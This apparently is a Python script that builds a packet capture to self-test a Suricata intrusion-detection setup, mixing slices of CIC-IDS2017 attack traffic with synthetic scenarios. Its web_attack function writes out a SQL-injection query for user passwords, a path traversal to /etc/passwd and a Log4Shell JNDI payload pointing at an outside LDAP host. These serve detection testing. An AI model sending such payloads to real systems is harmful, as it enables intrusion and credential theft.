"""Builds the recording used by the self-test. Usage: build_self_test.py PCAP_DIR

One file holds every scenario, each in its own 12-minute slot, so Suricata loads its rules once.
A harmless ARP packet per second moves Suricata's clock on between scenarios.
The CIC-IDS2017 attacker reached the lab through address translation and shows up as the internal
address 172.16.0.1. It is changed to an outside address, as it would look on a real network.
"""
import json
import lzma
import socket
import struct
import sys
from pathlib import Path

START, SLOT = 1_800_000_000, 720
ATTACKER = socket.inet_aton("203.0.113.50")  # reserved for documentation
OUTSIDE = {socket.inet_aton("172.16.0.1"), socket.inet_aton("205.174.165.73")}
VICTIM = socket.inet_aton("192.168.10.50")
OUT = Path(__file__).resolve().parent.parent / "server/selftest"
folder = Path(sys.argv[1])


def packet_near(f, pos):
    """The first pcapng packet block at or after a position: (offset, time)."""
    f.seek(pos)
    buf = f.read(400_000)
    i = buf.find(b"\x06\0\0\0")
    while 0 <= i < len(buf) - 70_000:
        length, _, hi, lo, cap, full = struct.unpack_from("<IIIIII", buf, i + 4)
        if length % 4 == 0 and 32 + cap <= length <= 70_000 and cap <= full and buf[i + length - 4:i + length] == buf[i + 4:i + 8]:
            return pos + i, ((hi << 32) | lo) / 1e6
        i = buf.find(b"\x06\0\0\0", i + 1)
    raise RuntimeError("no packet found")


def seek_time(f, size, want):
    """Finds a packet shortly before a time, without reading the whole file."""
    lo, hi = 0, size - 500_000
    while hi - lo > 5_000_000:
        mid = (lo + hi) // 2
        pos, t = packet_near(f, mid)
        lo, hi = (pos, hi) if t < want - 2 else (lo, mid)
    return lo


def read(name, start, seconds, keep):
    path = folder / name
    out = []
    with open(path, "rb", buffering=1 << 20) as f:
        f.seek(seek_time(f, path.stat().st_size, start))
        while len(head := f.read(8)) == 8:
            kind, length = struct.unpack("<II", head)
            block = f.read(length - 8)
            if kind != 6:
                continue
            _, hi, lo, cap = struct.unpack_from("<IIII", block)
            data, t = block[20:20 + cap], ((hi << 32) | lo) / 1e6
            if t > start + seconds + 2:
                break
            if start <= t < start + seconds and data[12:14] == b"\x08\x00":
                proto, src, dst = data[23], data[26:30], data[30:34]
                l4 = 14 + (data[14] & 15) * 4
                sport, dport = struct.unpack_from(">HH", data, l4) if proto in (6, 17) and len(data) >= l4 + 4 else (0, 0)
                if keep(proto, src, dst, sport, dport):
                    out.append((t - start, data))
    out.sort(key=lambda p: p[0])
    return out


def checksum(data):
    data += b"\0" * (len(data) % 2)
    total = sum(struct.unpack(f">{len(data) // 2}H", data))
    while total >> 16:
        total = (total & 0xFFFF) + (total >> 16)
    return ~total & 0xFFFF


def outside(data):
    """Gives the attacker its outside address and corrects the checksums. Many recorded packets had
    none, because the lab's network cards fill them in after the capture point."""
    d = bytearray(data)
    for at in (26, 30):
        if bytes(d[at:at + 4]) in OUTSIDE:
            d[at:at + 4] = ATTACKER
    size, end = (d[14] & 15) * 4, 14 + struct.unpack_from(">H", d, 16)[0]
    d[24:26] = b"\0\0"
    struct.pack_into(">H", d, 24, checksum(bytes(d[14:14 + size])))
    at = 14 + size + {6: 16, 17: 6}.get(d[23], 0)
    whole = end <= len(d) and not struct.unpack_from(">H", d, 20)[0] & 0x3FFF
    if d[23] in (6, 17) and whole:
        d[at:at + 2] = b"\0\0"
        pseudo = bytes(d[26:34]) + struct.pack(">BBH", 0, d[23], end - 14 - size)
        struct.pack_into(">H", d, at, checksum(pseudo + bytes(d[14 + size:end])) or 0xFFFF)
    return bytes(d)


def between(a, b):
    return lambda proto, src, dst, sport, dport: (src in a and dst in b) or (src in b and dst in a)


def tcp(src, sport, dst, dport, seq, ack, flags, payload=b""):
    ip = struct.pack(">BBHHHBBH4s4s", 0x45, 0, 40 + len(payload), 0, 0x4000, 64, 6, 0, src, dst)
    return b"\x02\0\0\0\0\2\x02\0\0\0\0\1\x08\0" + ip + struct.pack(">HHIIBBHHH", sport, dport, seq, ack, 0x50, flags, 64240, 0, 0) + payload


def conversation(t, sport, dport, turns):
    """A complete TCP connection. turns: (from_client, bytes)."""
    c, s, out = 1000, 5000, []
    def add(client, flags, payload=b""):
        nonlocal t, c, s
        a, b = ((ATTACKER, sport), (VICTIM, dport)) if client else ((VICTIM, dport), (ATTACKER, sport))
        out.append((t, tcp(*a, *b, c if client else s, 0 if flags == 2 else (s if client else c), flags, payload)))
        step = len(payload) + (1 if flags & 3 else 0)
        c, s = (c + step, s) if client else (c, s + step)
        t += 0.01
    add(True, 2), add(False, 18), add(True, 16)
    for client, payload in turns:
        add(client, 24, payload), add(not client, 16)
    add(True, 17), add(False, 17), add(True, 16)
    return out


def web_attack():
    paths = [
        "/products?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users--",
        "/download?file=../../../../etc/passwd",
        "/?q=${jndi:ldap://203.0.113.50:1389/a}",
    ]
    out = []
    for i, path in enumerate(paths):
        req = f"GET {path} HTTP/1.1\r\nHost: shop.example.com\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\n\r\n".encode()
        page = b"<html><body>Not found</body></html>"
        res = b"HTTP/1.1 404 Not Found\r\nServer: Apache\r\nContent-Type: text/html\r\nContent-Length: %d\r\n\r\n" % len(page) + page
        out += conversation(i * 5, 41000 + i, 80, [(True, req), (False, res)])
    return out


def ssh_guessing():
    out = []
    for i in range(30):
        out += conversation(i * 2, 42000 + i, 22, [
            (False, b"SSH-2.0-OpenSSH_8.9p1 Ubuntu-3\r\n"), (True, b"SSH-2.0-libssh_0.9.6\r\n"),
            (True, bytes(400)), (False, bytes(400)), (True, bytes(120)), (False, bytes(60)),
        ])
    return out


def connection(d):
    return frozenset([(d[26:30], d[34:36]), (d[30:34], d[36:38])])


def whole_connections(rows):
    """Drops TCP packets whose connection began before the slice. Suricata would misread those halves
    as the victim calling the attacker, which would make detection look faster than it is."""
    begun, out = set(), []
    for t, d in rows:
        if d[23] == 6:
            if d[47] & 0x12 == 0x02:  # SYN without ACK
                begun.add(connection(d))
            if connection(d) not in begun:
                continue
        out.append((t, d))
    return out


def without_large_transfers(rows, limit=60_000):
    """Leaves out connections above a size, to keep the file small."""
    size = {}
    for _, d in rows:
        size[connection(d)] = size.get(connection(d), 0) + len(d)
    return [(t, d) for t, d in rows if size[connection(d)] <= limit]


OFFICE = {socket.inet_aton(f"192.168.10.{n}") for n in (8, 14)}
MONDAY, FRIDAY = "Monday-WorkingHours.pcap", "Friday-WorkingHours.pcap"
scenarios = [
    ("port_scan", read(FRIDAY, 1499449905.4, 45, between(OUTSIDE, {VICTIM}))),
    ("flood", read(FRIDAY, 1499454000.0, 40, between(OUTSIDE, {VICTIM}))),
    ("botnet", read(FRIDAY, 1499432653.9, 300, lambda p, s, d, sp, dp: 8080 in (sp, dp) and (s in OUTSIDE or d in OUTSIDE))),
    ("web_attack", web_attack()),
    ("ssh_guessing", ssh_guessing()),
    ("normal", without_large_transfers(read(MONDAY, 1499086800.0, 120, lambda p, s, d, sp, dp: (s in OFFICE or d in OFFICE) and (53 in (sp, dp) or 443 in (sp, dp))))),
]
packets, index = [], []
for n, (key, rows) in enumerate(scenarios):
    base = START + n * SLOT
    # The slot starts with the first attack packet, so times are measured from there.
    rows = whole_connections(rows)
    first = rows[0][0]
    rows = [(base + t - first, outside(d)) for t, d in rows]
    packets += rows
    index.append({"id": key, "start": base, "seconds": round(rows[-1][0] - base, 1), "packets": len(rows)})
    print(key, len(rows), "packets", round(sum(len(d) for _, d in rows) / 1e6, 1), "MB", flush=True)
arp = b"\xff" * 6 + b"\x02\0\0\0\0\3\x08\x06" + struct.pack(">HHBBH6s4s6s4s", 1, 0x800, 6, 4, 1, b"\x02\0\0\0\0\3", VICTIM, bytes(6), VICTIM)
packets += [(START + s + 0.5, arp.ljust(60, b"\0")) for s in range(SLOT * len(scenarios))]
packets.sort(key=lambda p: p[0])

OUT.mkdir(parents=True, exist_ok=True)
raw = bytearray(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1))
for t, d in packets:
    raw += struct.pack("<IIII", int(t), int(t % 1 * 1e6), len(d), len(d)) + d
blob = lzma.compress(bytes(raw), preset=9)
(OUT / "attacks.pcap.xz").write_bytes(blob)
(OUT / "scenarios.json").write_text(json.dumps({"slotSeconds": SLOT, "scenarios": index}, indent=1) + "\n")
print("raw", round(len(raw) / 1e6, 1), "MB, compressed", round(len(blob) / 1e6, 2), "MB")
